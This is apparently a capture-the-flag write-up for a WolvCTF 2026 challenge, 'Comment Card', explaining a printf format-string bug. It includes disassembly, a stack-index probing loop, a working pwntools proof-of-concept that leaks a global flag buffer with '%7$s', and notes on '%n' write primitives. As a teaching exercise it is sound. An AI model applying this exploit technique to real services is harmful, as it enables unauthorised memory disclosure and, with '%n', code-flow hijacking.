---
title: Comment Card - Format String Read Primitive
tags:
  - ctf
  - pwn
  - format-string
  - printf
  - wolvctf
status: complete
updated: 2026-11-22
---

# 05 - Comment Card

**Service:** `nc comment-card.wolvctf-2026.kctf.cloud 1337`
**Files:** `dis.tar (7).gz` → `chal`
**Flag:** `wctf{c0mm3nt_hqwx3i5r9jhjik7d}`

> [!abstract] One-line summary
> The kiosk calls `printf(your_comment)` with no format string. We put the address of the global flag buffer on the stack and use `%7$s` to make `printf` read it as a string.

## 1. Recon

```bash
$ file chal
ELF 64-bit, dynamically linked, not stripped

$ checksec --file=chal
RELRO           STACK CANARY      NX            PIE
Full RELRO      No canary found   NX disabled   No PIE
```

Full RELRO means we cannot overwrite the GOT - but we do not need to. A read primitive is enough.

## 2. The two interesting functions

```text
4011b2  loadFlag
40120d  feedbackKiosk
40128e  main
```

`loadFlag`:

```asm
fopen("flag.txt", "r")
fgets(0x404040, 0x100, f)     ; global array named "flag"
fclose(f)
```

So the flag lives at the fixed global address **0x404040**.

`feedbackKiosk`:

```asm
sub rsp, 0x100
memset(rbp-0x100, 0, 0x100)
puts("=== Dining Hall Feedback Kiosk ===")
puts("Leave your comment: ")
read(0, rbp-0x100, 0xff)
printf("Thanks for your comment: ")       ; fixed format
printf(rbp-0x100)                        ; <-- BUG: user input is the format
putchar('\n')
```

## 3. Format string fundamentals

A format specifier like `%s` tells `printf`: "take an argument, treat it as a pointer to a NUL-terminated string, print it."

Where does that argument come from?

- Arguments 1-5 come from registers: `rsi`, `rdx`, `rcx`, `r8`, `r9`.
- Arguments 6 and beyond come from the stack.
- Positional syntax `%N$` selects the Nth variadic argument.

At the moment `printf(buf)` is called, `rsp == buf`. Therefore:

```text
%6$  -> first 8 bytes of buf
%7$  -> bytes 8..15 of buf
%8$  -> bytes 16..23 of buf
```

> [!important] The off-by-five trap
> Beginners often assume `%1$` is the first stack qword. It is not: the first five variadic arguments are in registers. **The first stack qword is `%6$`.**

## 4. Building the payload

We need an address at a stack-slot boundary and a format specifier that points at it.

```text
offset 0:  b'%7$s'      (4 bytes) + b'AAAA' (4 bytes padding)
offset 8:  p64(0x404040)
```

Why offset 8 → `%7$`? Because `%6$` reads offset 0, `%7$` reads offset 8.

We cannot put the address at offset 0, because `p64(0x404040)` starts with `40 40 40 00` - the fourth byte is NUL, which would terminate the format string before `%7$s` could be seen.

## 5. Finding the right index by probing

Rather than guessing, probe with `%N$p` and look for our address:

```python
for n in range(1, 16):
    payload = ('%%%d$p' % n).encode().ljust(8, b'A') + p64(0x404040)
    ...
```

Output:

```text
N= 1 -> 0x7ffd22099770AAAA@@@
N= 2 -> (nil)AAAA@@@
N= 3 -> (nil)AAAA@@@
N= 4 -> 0x19AAAA@@@
N= 5 -> (nil)AAAA@@@
N= 6 -> 0x4141414170243625AAAA@@@
N= 7 -> 0x404040AAAA@@@        <-- there it is
N= 8 -> (nil)AAAA@@@
```

`N=6` shows the ASCII bytes of our format string (`%$6p` + padding) interpreted as an integer - proof that index 6 is the start of the buffer. Index 7 is the address we planted.

## 6. Full PoC

```python
from pwn import *

context.arch = 'amd64'
context.log_level = 'warn'

HOST = 'comment-card.wolvctf-2026.kctf.cloud'
PORT = 1337
FLAG_ADDR = 0x404040

payload  = b'%7$s'          # print the string at arg 7
payload += b'AAAA'          # pad to offset 8
payload += p64(FLAG_ADDR)   # global flag buffer

io = remote(HOST, PORT)
io.recvuntil(b'Leave your comment: ')
io.send(payload)
print(io.recvall(timeout=5).decode().strip())
```

## 7. Output

```text
Thanks for your comment: wctf{c0mm3nt_hqwx3i5r9jhjik7d}
AAAA@@@
```

The trailing `AAAA@@@` is the literal padding plus the non-ASCII bytes of the address that `printf` echoes back. Harmless.

## 8. Lessons

- Never pass user input as the `format` argument. Use `printf("%s", input)`.
- Positional specifiers (`%N$`) make reliable exploits: you control where the pointer lives and which argument index reads it.
- `%p` is for leaking pointers; `%s` is for dereferencing them. Probe with `%p` first, then switch to `%s`.
- A NUL byte inside `p64(address)` can truncate your format string - plan the layout so the format specifier comes first.

## Variants worth knowing

| Specifier | Effect |
|---|---|
| `%p` | Print a pointer value (hex) |
| `%s` | Dereference a pointer and print a string |
| `%n` | **Write** the number of characters printed so far to a pointer |
| `%c` | Print a character |
| `%N$p` | Positional form - select argument N |

`%n` turns a format string into a write primitive, which can overwrite GOT entries or return addresses. It was not needed here, but it is the natural next step after this challenge.

## Next

[[06 - Deferred Receipt]] - a logic bug where a saved pointer outlives the object it points to.
